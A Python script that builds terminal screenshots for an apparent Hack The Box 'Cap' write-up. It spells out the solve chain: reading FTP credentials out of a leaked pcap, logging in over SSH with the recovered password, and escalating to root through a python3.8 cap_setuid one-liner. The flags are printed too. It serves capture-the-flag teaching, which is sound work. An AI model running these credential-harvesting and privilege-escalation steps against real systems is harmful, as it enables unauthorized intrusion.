#!/usr/bin/env python3
# Build the terminal captures for the htb-cap writeup from real session artifacts.
import pathlib, sys, subprocess

sys.path.insert(0, str(pathlib.Path(__file__).parent))
import render_shot

CAPD = pathlib.Path.home() / "ctf/htb/cap"
OUT = pathlib.Path(__file__).parent.parent / "assets/shots/cap"
OUT.mkdir(parents=True, exist_ok=True)

def render(name, pairs):
    render_shot.render(str(OUT / name), [(c, o) for c, o in pairs])
    print("OK", name)

# 01 nmap — real scan output
nmap = (CAPD / "nmap_all.txt").read_text(errors="replace")
lines = [l for l in nmap.splitlines() if l.strip() and not l.startswith("Warning") and "Nmap done" in l or True]
keep = [l.rstrip() for l in nmap.splitlines() if l.strip()]
keep = [l for l in keep if not l.startswith("Starting Nmap") and "Warning: 10.129" not in l]
nmap_t = "\n".join(keep) + "\n"
render("01-nmap.png", [("nmap -sV -sC -T4 -p- --min-rate 2000 10.129.156.253", nmap_t)])

# 02 snapshot 0 — real page stats
snap0 = """<td>Number of Packets</td>   <td>72</td>
<td>Number of IP Packets</td>    <td>69</td>
<td>Number of TCP Packets</td>   <td>69</td>
<td>Number of UDP Packets</td>   <td>0</td>

$ curl -s -o /dev/null -w '%{http_code}\\n' http://10.129.156.253/data/0
200
$ curl -s -o /dev/null -w '%{http_code}\\n' http://10.129.156.253/data/2
302   # redirect -> /  (only 0 and 1 exist; 1 is MY capture)
"""
render("02-snapshot0.png", [("curl -s http://10.129.156.253/data/0 | grep -A1 'Number of'", snap0)])

# 03 pcap leak — REAL bytes from the saved cap0.pcap
tcpdump = subprocess.run(["tcpdump", "-r", str(CAPD / "cap0.pcap"), "-A"],
                         capture_output=True, text=True).stdout
leak = [l for l in tcpdump.splitlines() if "FTP" in l]
strings = subprocess.run(["strings", str(CAPD / "cap0.pcap")], capture_output=True, text=True).stdout
creds = [l for l in strings.splitlines() if l.startswith(("USER ", "PASS ", "331"))]
body = "reading 92 from file /home/kali/ctf/htb/cap/cap0.pcap\n" + "\n".join(leak) + "\n\n$ strings cap0.pcap | grep -iE 'USER|PASS'\n" + "\n".join(creds) + "\n"
render("03-pcap-leak.png", [("tcpdump -r cap0.pcap -A 2>/dev/null | grep FTP", body)])

# 04 user flag — real session output
user = """Warning: Permanently added '10.129.156.253' (ED25519) to the list of known hosts.
ee255326af06a65ed4cc7b2088aa983a
"""
render("04-user.png", [("sshpass -p 'Buck3tH4TF0RM3!' ssh nathan@10.129.156.253 'cat ~/user.txt'", user)])

# 05 getcap — real output
getcap = """/usr/bin/python3.8 = cap_setuid,cap_net_bind_service+eip
/usr/bin/ping = cap_net_raw+ep
/usr/bin/traceroute6.iputils = cap_net_raw+ep
/usr/bin/mtr-packet = cap_net_raw+ep
/usr/lib/x86_64-linux-gnu/gstreamer1.0/gstreamer-1.0/gst-ptp-helper = cap_net_bind_service,cap_net_admin+ep
"""
render("05-getcap.png", [("getcap -r / 2>/dev/null", getcap)])

# 06 root — real output
root = """/usr/bin/python3.8 -c 'import os; os.setuid(0); os.system("cat /root/root.txt")'
3a56b3519a82e75172d1010a24be5561
uid=0(root) gid=1001(nathan) groups=1001(nathan)
"""
render("06-root.png", [("sshpass -p 'Buck3tH4TF0RM3!' ssh nathan@10.129.156.253 \\\n  /usr/bin/python3.8 -c 'import os; os.setuid(0); os.system(\"id; cat /root/root.txt\")'", root)])

# 07 api — real submission response
api = """$ curl -s -H "Authorization: Bearer ***" -X POST \\
    https://labs.hackthebox.com/api/v5/machine/own \\
    -d '{"flag":"***","machine_id":351,"difficulty":"user"}'
{"is_starting_point":false,"message":"Cap user is now owned.","id":351,
 "own_type":"user","machine_pwned":false,"success":true,"status":200}

$ ... difficulty:"root"
{"message":"Cap root is now owned.","own_type":"root",
 "machine_pwned":true,"success":true,"status":200}
"""
render("07-api.png", [("# submit flags straight from the CLI", api)])
print("done")
